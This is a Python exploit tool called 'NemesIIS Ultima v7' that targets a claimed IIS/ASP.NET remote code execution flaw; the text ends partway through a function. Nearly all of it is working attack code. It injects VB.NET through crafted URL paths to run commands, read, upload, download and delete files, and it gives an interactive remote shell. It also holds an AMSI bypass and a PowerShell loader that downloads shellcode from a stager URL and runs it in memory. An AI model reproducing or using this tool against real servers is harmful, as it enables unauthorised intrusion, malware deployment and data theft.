#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
NemesIIS Ultima v7 — CVE-2026-142748
=====================================

v7 fixes:
  * -File approach: upload loader as .ps1, run via `powershell -File`
    (was -EncodedCommand inline → hit ASP.NET 2048-char maxQueryStringLength
    → PS never started → no HTTP request → no debug log)
  * Debug log has random suffix (avoids permission conflicts)
  * Checkpoints: START / DOWNLOAD_OK / THREAD_OK
  * Query string length warning (> 1800 chars)
  * URL mode skips stager.bin upload (only .ps1 upload needed)
  * Raw docstring (fixes \W SyntaxWarning)

Authorized testing only.
"""

import argparse, base64, copy, json, os, random, re, socket, ssl, sys, threading, time, uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlsplit, quote

LS = "\u2028"; LQ = "\u201c"; RQ = "\u201d"
RCE_PREFIX = "NEMESIIS-RCE:"
TOKEN_HEADER = "X-NT"
SAFE = frozenset("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-._~!'()*:,=&;@$")
MAX_SEGMENT_DEFAULT = 4096
DOTS_DEFAULT = 8
PAD = 42
DEFAULT_TEMP_DIR = "C:\\Windows\\Temp"
CACHE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".nemesiis_ultima_cache.json")
PAGE_CANDIDATES = ("/default.aspx", "/Default.aspx", "/index.aspx", "/Index.aspx", "/home.aspx", "/Home.aspx", "/iisstart.aspx")

AMSI_BYPASS = (
    "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
    ".GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true);"
)

SHELLCODE_LOADER_URL = (
    "$d=(New-Object Net.WebClient).DownloadData('{url}');"
    "$p=[System.Runtime.InteropServices.Marshal]::AllocHGlobal($d.Length);"
    "[System.Runtime.InteropServices.Marshal]::Copy($d,0,$p,$d.Length);"
    "$x=Add-Type -MemberDefinition '[DllImport(\"kernel32.dll\")] public static extern bool VirtualProtect(IntPtr a,uint b,uint c,out uint d);[DllImport(\"kernel32.dll\")] public static extern IntPtr CreateThread(IntPtr a,uint b,IntPtr c,IntPtr d,uint e,IntPtr f);' -Name REF1 -Namespace REF2 -PassThru;"
    "$o=0;"
    "[REF2.REF1]::VirtualProtect($p,[uint32]$d.Length,0x40,[ref]$o);"
    "[REF2.REF1]::CreateThread([IntPtr]::Zero,0,$p,[IntPtr]::Zero,0,[IntPtr]::Zero);"
    "while($true){Start-Sleep -Seconds 60}"
)

SHELLCODE_LOADER_LOCAL = (
    "$d=[IO.File]::ReadAllBytes('{path}');"
    "$p=[System.Runtime.InteropServices.Marshal]::AllocHGlobal($d.Length);"
    "[System.Runtime.InteropServices.Marshal]::Copy($d,0,$p,$d.Length);"
    "$x=Add-Type -MemberDefinition '[DllImport(\"kernel32.dll\")] public static extern bool VirtualProtect(IntPtr a,uint b,uint c,out uint d);[DllImport(\"kernel32.dll\")] public static extern IntPtr CreateThread(IntPtr a,uint b,IntPtr c,IntPtr d,uint e,IntPtr f);' -Name REF1 -Namespace REF2 -PassThru;"
    "$o=0;"
    "[REF2.REF1]::VirtualProtect($p,[uint32]$d.Length,0x40,[ref]$o);"
    "[REF2.REF1]::CreateThread([IntPtr]::Zero,0,$p,[IntPtr]::Zero,0,[IntPtr]::Zero);"
    "while($true){Start-Sleep -Seconds 60}"
)

_WINSXS_BASE = "Windows/WinSxS/"

WINSXS_DIRS = (
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)

WINSXS_PAGES = (
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c", "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9", "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7", "logon.aspx"),
)

class _C:
    RESET = "\x1b[0m"; BOLD = "\x1b[1m"; RED = "\x1b[91m"
    GREEN = "\x1b[92m"; YELLOW = "\x1b[93m"; CYAN = "\x1b[96m"

USE_COLOR = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
def colorize(t, *c): return "".join(c) + str(t) + _C.RESET if USE_COLOR else str(t)
def info(m=""): print(colorize("[*]", _C.CYAN), m, flush=True)
def good(m=""): print(colorize("[+]", _C.GREEN, _C.BOLD), m, flush=True)
def bad(m=""):  print(colorize("[-]", _C.RED, _C.BOLD), m, flush=True)
def warn(m=""): print(colorize("[!]", _C.YELLOW, _C.BOLD), m, flush=True)

def _obfuscate_ps(text):
    return text.replace("New-Object", "N''ew-Obj''ect")

def pct(text):
    out = []
    for ch in text:
        if ch in SAFE: out.append(ch)
        else:
            for b in ch.encode("utf-8"): out.append("%%%02X" % b)
    return "".join(out)

def check_segment(seg):
    for f in ("/", "?", "\\", "\r", "\n", "\x00"):
        if f in seg: raise ValueError("forbidden char %r" % f)
    if '"' in seg: raise ValueError("ASCII double quote")

def assert_segment(seg, limit):
    if limit and len(seg) > limit:
        raise SystemExit("[!] segment %d > %d" % (len(seg), limit))

def decode_console(data):
    if isinstance(data, bytes):
        if data.startswith(b"\xff\xfe"):
            try: return data[2:].decode("utf-16-le")
            except UnicodeDecodeError: pass
        if data.startswith(b"\xfe\xff"):
            try: return data[2:].decode("utf-16-be")
            except UnicodeDecodeError: pass
        if data.startswith(b"\xef\xbb\xbf"):
            try: return data[3:].decode("utf-8")
            except UnicodeDecodeError: pass
        for enc in ("utf-8", "gbk", "cp936"):
            try: return data.decode(enc)
            except UnicodeDecodeError: continue
        return data.decode("utf-8", "replace")
    return data

def _is_error_page(text):
    if not text: return False
    head = text[:500].lower().lstrip()
    if not (head.startswith("<!doctype html") or head.startswith("<html") or head.startswith("<head")):
        return False
    full = text[:3000].lower()
    return any(m in full for m in (
        "<title>server error", "<title>runtime error", "<title>compilation error",
        "server error in '/'", "server error in '/", "http error 400", "http error 500",
        "bad request - invalid url"))

class NetError(Exception): pass

def _recv_all(sock, timeout):
    sock.settimeout(timeout); chunks = []
    while True:
        try: d = sock.recv(65536)
        except (socket.timeout, OSError): break
        if not d: break
        chunks.append(d)
    return b"".join(chunks)

def _dechunk(body):
    out, rest = [], body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try: size = int(line.split(b";", 1)[0], 16)
        except ValueError: return body
        if size == 0: return b"".join(out)
        out.append(rest[:size]); rest = rest[size + 2:]
    return b"".join(out)

def _parse_proxy(proxy):
    if proxy.startswith("socks5://"): kind, rest = "socks5", proxy[9:]
    elif proxy.startswith("socks5h://"): kind, rest = "socks5", proxy[10:]
    elif proxy.startswith("http://"): kind, rest = "http", proxy[7:]
    elif proxy.startswith("https://"): kind, rest = "http", proxy[8:]
    else: raise NetError("bad proxy")
    if "@" in rest: rest = rest.rsplit("@", 1)[1]
    host, _, port = rest.partition(":")
    return kind, host, int(port or (1080 if kind == "socks5" else 8080))

def _socks5(ph, pp, dh, dp, timeout):
    s = socket.create_connection((ph, pp), timeout)
    try:
        s.sendall(b"\x05\x01\x00")
        r = s.recv(2)
        if len(r) < 2 or r[0] != 5 or r[1] != 0: raise NetError("SOCKS5 auth rejected")
        dest = dh.encode() if all(ord(c) < 128 for c in dh) else dh.encode("idna")
        s.sendall(b"\x05\x01\x00\x03" + bytes([len(dest)]) + dest + dp.to_bytes(2, "big"))
        h = s.recv(4)
        if len(h) < 4 or h[1] != 0: raise NetError("SOCKS5 connect failed")
        at = h[3]
        if at == 1: s.recv(4)
        elif at == 3: n = s.recv(1)[0]; s.recv(n)
        elif at == 4: s.recv(16)
        s.recv(2); return s
    except Exception:
        try: s.close()
        except Exception: pass
        raise

def _http_connect(ph, pp, dh, dp, timeout):
    s = socket.create_connection((ph, pp), timeout)
    try:
        s.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n" % (dh, dp, dh, dp)).encode("ascii"))
        buf = bytearray()
        while b"\r\n\r\n" not in buf:
            c = s.recv(4096)
            if not c: raise NetError("proxy closed")
            buf += c
        if b" 200 " not in bytes(buf).split(b"\r\n", 1)[0]: raise NetError("CONNECT failed")
        return s
    except Exception:
        try: s.close()
        except Exception: pass
        raise

_TLS = {}
def _tls_ctx(insecure):
    c = _TLS.get(bool(insecure))
    if c is None:
        c = ssl.create_default_context()
        if insecure: c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
        _TLS[bool(insecure)] = c
    return c

def open_conn(host, port, tls, timeout, proxy=None, insecure=True):
    if proxy:
        kind, ph, pp = _parse_proxy(proxy)
        sock = _socks5(ph, pp, host, port, timeout) if kind == "socks5" else _http_connect(ph, pp, host, port, timeout)
    else:
        try: sock = socket.create_connection((host, port), timeout)
        except socket.gaierror as e: raise NetError("DNS failed: %s" % e)
        except ConnectionRefusedError: raise NetError("refused %s:%d" % (host, port))
        except socket.timeout: raise NetError("connect timeout")
        except OSError as e: raise NetError("connect failed: %s" % e)
    if tls:
        try: sock = _tls_ctx(insecure).wrap_socket(sock, server_hostname=host)
        except ssl.SSLError as e:
            try: sock.close()
            except Exception: pass
            raise NetError("TLS failed: %s" % e)
    return sock

def http_req(url, path, headers=None, timeout=15.0, verify_tls=False, proxy=None, ua=None):
    p = urlsplit(url)
    if p.scheme not in ("http", "https") or not p.hostname:
        raise SystemExit("target must be http(s)://host[:port]")
    tls = p.scheme == "https"; host = p.hostname; port = p.port or (443 if tls else 80)
    user_agent = ua or "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    lines = ["GET " + path + " HTTP/1.1", "Host: " + p.netloc, "User-Agent: " + user_agent,
             "Accept: */*", "Accept-Encoding: identity", "Connection: close"]
    for k, v in (headers or {}).items(): lines.append("%s: %s" % (k, v))
    req = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")
    sock = open_conn(host, port, tls, timeout, proxy=proxy, insecure=not verify_tls)
    try:
        sock.sendall(req); return _recv_all(sock, timeout)
    except OSError as e: raise NetError("send/recv: %s" % e)
    finally:
        try: sock.close()
        except Exception: pass

def split_resp(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower(): body = _dechunk(body)
    return head.decode("latin-1"), body

def status_of(head):
    line = head.split("\r\n", 1)[0] if head else ""
    p = line.split()
    return p[1] if len(p) >= 2 and p[1].isdigit() else None

def vb_body(kind):
    if kind == "check":
        return ["Dim r=HttpContext.Current.Response",
                "r.Write(" + LQ + RCE_PREFIX + RQ + " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ") & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
                "r.End"]
    if kind == "spawn":
        return ["Diagnostics.Process.Start(" + LQ + "cmd" + RQ + ",HttpContext.Current.Request.QueryString(" + LQ + "c" + RQ + ")).WaitForExit(30000)"]
    if kind == "read":
        return ["Dim r=HttpContext.Current.Response",
                "Dim p=HttpContext.Current.Request.QueryString(" + LQ + "p" + RQ + ")",
                "If IO.File.Exists(p) Then r.WriteFile(p)", "r.End"]
    if kind == "upload_chunk":
        return ["Dim h=HttpContext.Current.Request.Headers:Dim p=h(" + LQ + "P" + RQ + "):Dim d=Convert.FromBase64String(h(" + LQ + "D" + RQ + ")):Dim f=IO.File.Open(p,6):f.Write(d,0,d.Length):f.Close()"]
    if kind == "download":
        return ["Dim r=HttpContext.Current.Response",
                "r.Write(Convert.ToBase64String(IO.File.ReadAllBytes(HttpContext.Current.Request.QueryString(" + LQ + "p" + RQ + "))))",
                "r.End"]
    if kind == "rm":
        return ["Dim p=HttpContext.Current.Request.QueryString(" + LQ + "p" + RQ + ")",
                "If IO.File.Exists(p) Then IO.File.Delete(p)",
                "HttpContext.Current.Response.End"]
    raise ValueError("unknown kind %r" % kind)

def build_payload(kind, colon=True):
    body = vb_body(kind)
    lines = [(":" if colon else "") + RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New",
             *body, "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"]
    return LS.join(lines)

def _make_segment(payload, nonce):
    seg = payload + LS + "'" + nonce
    check_segment(seg); return seg

def build_path_universal(target_rel, base_path, payload, nonce, dots=DOTS_DEFAULT, max_segment=MAX_SEGMENT_DEFAULT, query="x"):
    seg = _make_segment(payload, nonce); assert_segment(seg, max_segment)
    comps = target_rel.split("/"); depth = 1 + dots + len(comps) + 1
    return (base_path.rstrip("/") + "/(X(A))/" + pct(seg) + "/..." * dots + "/" + target_rel
            + "/" + "s" * PAD + "/..?" + "\\.." * depth + "?" + query)

def build_path_page_cookieless(page, base_path, payload, nonce, max_segment=MAX_SEGMENT_DEFAULT, query="x"):
    seg = _make_segment(payload, nonce); assert_segment(seg, max_segment)
    parts = page.strip("/").split("/"); depth = 1 + 1 + len(parts) + 1
    return (base_path.rstrip("/") + "/(X(A))/" + pct(seg) + "/..." + "/" + "/".join(parts)
            + "/" + "s" * PAD + "/..?" + "\\.." * depth + "?" + query)

def build_path_page(page, base_path, payload, nonce, min_segment=250, max_segment=MAX_SEGMENT_DEFAULT):
    raw = _make_segment(payload, nonce)
    seg = "A" * max(0, min_segment - len(raw)) + raw
    assert_segment(seg, max_segment)
    return base_path.rstrip("/") + "/" + pct(seg) + "/..%20/" + page.lstrip("/")

def _cache_load():
    try:
        with open(CACHE_FILE, "r", encoding="utf-8") as fh:
            d = json.load(fh); return d if isinstance(d, dict) else {}
    except (OSError, ValueError): return {}

_CACHE_LOCK = threading.Lock()
def _ck(target, base): return "%s|%s" % (target.rstrip("/"), base or "/")
def _cache_get(target, base):
    with _CACHE_LOCK: e = _cache_load().get(_ck(target, base))
    return e if isinstance(e, dict) else {}

def _cache_put(target, base, **f):
    with _CACHE_LOCK:
        d = _cache_load(); k = _ck(target, base)
        e = d.get(k) if isinstance(d.get(k), dict) else {}
        e.update({kk: vv for kk, vv in f.items() if vv}); d[k] = e
        try:
            tmp = CACHE_FILE + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh: json.dump(d, fh, ensure_ascii=False, indent=1)
            os.replace(tmp, CACHE_FILE)
        except OSError: pass

def _send_retry(url, path, headers, args, tries=2):
    last = None
    for attempt in range(tries):
        try:
            raw = http_req(url, path, headers=headers, timeout=args.timeout,
                           verify_tls=getattr(args, "verify_tls", False),
                           proxy=getattr(args, "proxy", None),
                           ua=getattr(args, "user_agent", None))
            if raw: return raw
        except NetError as e: last = e
        if attempt + 1 < tries: time.sleep(0.3 * (attempt + 1))
    if last: raise last
    return b""

class Engine:
    def __init__(self, target, args):
        self.target = target if "://" in target else "http://" + target
        self.args = args
        self.nonce = uuid.uuid4().hex[:8]
        self.technique = None; self.landing = None
        self.page = getattr(args, "page", None)

    def _q(self, extra=None):
        parts = ["x=" + uuid.uuid4().hex[:8]]
        if extra: parts.append(extra)
        return "&".join(parts)

    def _build(self, payload, technique, target_rel, query):
        base = getattr(self.args, "base_path", "/") or "/"
        if technique == "page":
            return build_path_page(self.page, base, payload, self.nonce,
                                   min_segment=getattr(self.args, "min_segment", 250),
                                   max_segment=getattr(self.args, "max_segment", MAX_SEGMENT_DEFAULT))
        if technique == "page-cookieless":
            return build_path_page_cookieless(self.page, base, payload, self.nonce,
                                              max_segment=getattr(self.args, "max_segment", MAX_SEGMENT_DEFAULT),
                                              query=query)
        return build_path_universal(target_rel, base, payload, self.nonce,
                                    dots=getattr(self.args, "dots", DOTS_DEFAULT),
                                    max_segment=getattr(self.args, "max_segment", MAX_SEGMENT_DEFAULT),
                                    query=query)

    def send(self, payload, technique, target_rel, headers, query, tries=2):
        self.nonce = uuid.uuid4().hex[:8]
        path = self._build(payload, technique, target_rel, query)
        if getattr(self.args, "dry_run", False):
            print("GET " + path); return None
        raw = _send_retry(self.target, path, headers, self.args, tries=tries)
        head, body = split_resp(raw)
        return status_of(head), body, path

    def _candidates(self):
        if getattr(self.args, "page_path", None): return [("universal", self.args.page_path)]
        winsxs_arg = getattr(self.args, "winsxs", None)
        winsxs_file = getattr(self.args, "winsxs_file", None)
        dirs = list(winsxs_arg) if winsxs_arg else list(WINSXS_DIRS)
        if winsxs_file:
            try:
                with open(winsxs_file, "r", encoding="utf-8") as fh:
                    for line in fh:
                        line = line.split("#", 1)[0].strip()
                        if line and line not in dirs: dirs.append(line)
            except OSError: pass
        out = [("universal", _WINSXS_BASE + d + "/default.aspx") for d in dirs]
        out += [("universal", _WINSXS_BASE + d + "/" + p) for d, p in WINSXS_PAGES]
        return out

    def resolve(self, force=None):
        if self.technique and self.landing and not force: return True
        cached = _cache_get(self.target, getattr(self.args, "base_path", "/"))
        if cached.get("technique") and cached.get("landing") and not force:
            self.technique = cached["technique"]; self.landing = cached["landing"]
            if cached.get("page"): self.page = cached["page"]
            return True
        techniques = [force] if force else [getattr(self.args, "technique", "auto")]
        if techniques == ["auto"]: techniques = ["universal", "page-cookieless", "page"]
        for tech in techniques:
            if tech in ("page", "page-cookieless") and not self.page:
                for page in PAGE_CANDIDATES:
                    try:
                        raw = _send_retry(self.target, page, {}, self.args, tries=1)
                        head, _ = split_resp(raw)
                        if status_of(head) == "200": self.page = page; break
                    except NetError: continue
                if not self.page: continue
            token = uuid.uuid4().hex; marker = RCE_PREFIX + token + ":"
            payload = build_payload("check", colon=(tech != "page"))
            cands = [("page", "")] if tech in ("page", "page-cookieless") else self._candidates()
            counts = {}
            for idx, (_, trel) in enumerate(cands, 1):
                if getattr(self.args, "dry_run", False):
                    try: self.send(payload, tech, trel, {TOKEN_HEADER: token}, self._q(), tries=1)
                    except (NetError, SystemExit): pass
                    continue
                try:
                    r = self.send(payload, tech, trel, {TOKEN_HEADER: token}, self._q(), tries=2)
                except (NetError, SystemExit): continue
                if r is None: continue
                status, body, _ = r
                counts[status] = counts.get(status, 0) + 1
                text = body.decode("latin-1", "replace")
                if marker in text:
                    self.technique = tech; self.landing = trel
                    _cache_put(self.target, getattr(self.args, "base_path", "/"),
                               technique=tech, landing=trel, page=self.page)
                    return True
                if status == "400" and counts.get("400", 0) >= 2: break
                if status == "403" and counts.get("403", 0) >= 3: break
                if (tech == "universal" and idx >= 20 and
                    all("500" in s or s == "(no response)" for s in counts)): break
        return False

    def check(self): return self.resolve()

    def _cmdline(self, command, temp_file, shell_type):
        if shell_type == "ps":
            ps_cmd = '%s > "%s" 2>&1' % (command, temp_file)
            b64 = base64.b64encode(ps_cmd.encode("utf-16-le")).decode()
            return '/c powershell -nop -NonI -w hidden -EncodedCommand ' + b64
        return '/c %s > "%s" 2>&1' % (command, temp_file)

    def execute(self, command, shell_type=None, temp_file=None):
        if not self.technique:
            if not self.resolve(): return None
        if shell_type is None: shell_type = getattr(self.args, "shell_type", "cmd") or "cmd"
        if not temp_file:
            td = getattr(self.args, "temp_dir", DEFAULT_TEMP_DIR)
            temp_file = td.rstrip("\\") + "\\nms" + uuid.uuid4().hex[:8]
        cmdline = self._cmdline(command, temp_file, shell_type)
        # Warn if query string is close to ASP.NET's 2048-byte default limit
        q_len = len(quote(cmdline, safe=""))
        if q_len > 1800:
            warn("query string %d chars — approaching ASP.NET 2048 limit; PS may be rejected" % q_len)
        spawn = build_payload("spawn", colon=(self.technique != "page"))
        read = build_payload("read", colon=(self.technique != "page"))
        try:
            self.send(spawn, self.technique, self.landing, {},
                      self._q("c=" + quote(cmdline, safe="")), tries=2)
        except (SystemExit, NetError) as exc:
            if getattr(self.args, "verbose", False):
                warn("spawn: %s" % str(exc).splitlines()[0])
        time.sleep(0.8)
        for _ in range(max(getattr(self.args, "read_retries", 5), 5)):
            try:
                r = self.send(read, self.technique, self.landing, {},
                              self._q("p=" + quote(temp_file, safe="")), tries=2)
            except (NetError, SystemExit):
                time.sleep(0.8); continue
            if r is None: return None
            status, body, _ = r
            text = decode_console(body)
            if _is_error_page(text): text = ""
            if text.strip(): return text
            if status not in ("200", "500"): break
            time.sleep(0.8)
        if not getattr(self.args, "no_cleanup", False):
            try:
                rm = build_payload("rm", colon=(self.technique != "page"))
                self.send(rm, self.technique, self.landing, {},
                          self._q("p=" + quote(temp_file, safe="")), tries=1)
            except (NetError, SystemExit): pass
        return ""

    def upload(self, remote_path, data_bytes, chunk_size=4096):
        if not self.technique:
            if not self.resolve(): return False
        if not data_bytes: return False
        try:
            rm = build_payload("rm", colon=(self.technique != "page"))
            self.send(rm, self.technique, self.landing, {},
                      self._q("p=" + quote(remote_path, safe="")), tries=1)
        except (NetError, SystemExit): pass
        payload = build_payload("upload_chunk", colon=(self.technique != "page"))
        total = (len(data_bytes) + chunk_size - 1) // chunk_size
        for i in range(0, len(data_bytes), chunk_size):
            chunk = data_bytes[i:i + chunk_size]
            b64 = base64.b64encode(chunk).decode("ascii")
            try:
                r = self.send(payload, self.technique, self.landing,
                              {"P": remote_path, "D": b64}, self._q(), tries=2)
            except (NetError, SystemExit) as exc:
                bad("chunk %d/%d: %s" % (i // chunk_size + 1, total, str(exc).splitlines()[0])); return False
            if r is None: return False
            status, _, _ = r
            if status not in ("200", "500"):
                bad("chunk %d/%d: HTTP %s" % (i // chunk_size + 1, total, status)); return False
        return True

    def download(self, remote_path):
        if not self.technique:
            if not self.resolve(): return None
        payload = build_payload("download", colon=(self.technique != "page"))
        try:
            r = self.send(payload, self.technique, self.landing, {},
                          self._q("p=" + quote(remote_path, safe="")), tries=2)
        except (NetError, SystemExit) as exc:
            bad("download: %s" % str(exc).splitlines()[0]); return None
        if r is None: return None
        status, body, _ = r
        if status not in ("200", "500"): return None
        text = body.decode("latin-1", "replace").strip()
        cands = re.findall(r"[A-Za-z0-9+/=]{8,}", text)
        if not cands: return None
        try: return base64.b64decode(max(cands, key=len))
        except Exception: return None

def _mk(args): return Engine(args.target, args)

def cmd_check(args):
    e = _mk(args)
    if e.check():
        good("VULNERABLE  technique=%s  landing=%s" % (e.technique, e.landing or "(page)"))
        return 0
    bad("not confirmed"); return 2

def cmd_exec(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    out = e.execute(args.cmd)
    if out is None: bad("execution failed"); return 1
    if out == "": warn("empty output"); return 0
    sys.stdout.write(out)
    if not out.endswith("\n"): sys.stdout.write("\n")
    return 0

def cmd_shell(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    info("technique=%s  landing=%s" % (e.technique, e.landing or "(page)"))
    st = getattr(args, "shell_type", "cmd") or "cmd"
    info("shell-type=%s — 'exit' to quit" % st)
    cwd = None
    while True:
        try: line = input("> ").strip()
        except (EOFError, KeyboardInterrupt): break
        if not line: continue
        if line.lower() in ("exit", "quit"): break
        if line.lower().startswith("cd ") or line.lower() == "cd":
            target = line[2:].strip() if len(line) > 2 else ""
            if st == "cmd": probe = (f"cd {target} && cd" if target else "cd")
            else: probe = (f"Set-Location {target}; pwd" if target else "pwd")
            out = e.execute(probe, shell_type=st)
            if out and out.strip():
                lines = [l.strip() for l in out.strip().splitlines() if l.strip()]
                if lines:
                    cwd = lines[-1]; print(cwd)
            continue
        if cwd:
            cmd = (f'cd "{cwd}" && {line}') if st == "cmd" else (f'Set-Location "{cwd}"; {line}')
        else:
            cmd = line
        out = e.execute(cmd, shell_type=st)
        if out is None: bad("failed")
        elif out == "": warn("empty output")
        else:
            sys.stdout.write(out)
            if not out.endswith("\n"): sys.stdout.write("\n")
    return 0

def _build_loader_script(remote_path, stager_url, debug_log=None, amsi=False):
    """Build the PS loader script. Adds checkpoints when debug_log is set."""
    if stager_url:
        script = SHELLCODE_LOADER_URL.replace("{url}", stager_url)
    else:
        script = SHELLCODE_LOADER_LOCAL.replace("{path}", remote_path)
    if debug_log:
        log = debug_log
        cp_start = '"START"|Out-File -Append -FilePath "' + log + '";'
        cp_dl = '"DOWNLOAD_OK"|Out-File -Append -FilePath "' + log + '";'
        cp_th = '"THREAD_OK"|Out-File -Append -FilePath "' + log + '";'
        script_with_cp = script.replace(
            ");$p=[System.Runtime", ");" + cp_dl + "$p=[System.Runtime", 1
        ).replace(
            ");while($true)", ");" + cp_th + "while($true)", 1
        )
        script = "try {" + cp_start + script_with_cp + '} catch {$_|Out-File -Append -FilePath "' + log + '"}'
    if amsi:
        script = AMSI_BYPASS + "\n" + script
    return script

def cmd_run(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2

    method = getattr(args, "method", "auto") or "auto"
    stager_url = getattr(args, "stager_url", None)
    if method == "auto":
        method = "shellcode" if args.local_file.lower().endswith(".bin") else "wmi-ps"

    try:
        with open(args.local_file, "rb") as fh: data = fh.read()
    except OSError as exc:
